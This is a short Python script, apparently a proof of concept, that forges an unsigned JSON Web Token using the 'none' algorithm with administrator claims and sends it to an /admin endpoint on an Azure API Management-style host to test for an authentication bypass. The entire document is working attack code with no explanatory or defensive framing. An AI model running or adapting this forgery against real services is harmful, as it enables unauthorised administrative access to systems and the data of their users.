import jwt
payload = {"sub": "admin", "role": "administrator"}

forged_token = jwt.encode(payload, "", algorithm="none")

headers = {"Authorization": f"Bearer {forged_token}"}
response = requests.get("https://api.example.azure-api.net/admin", headers=headers)

print("Status Code:", response.status_code)
print(response.text)
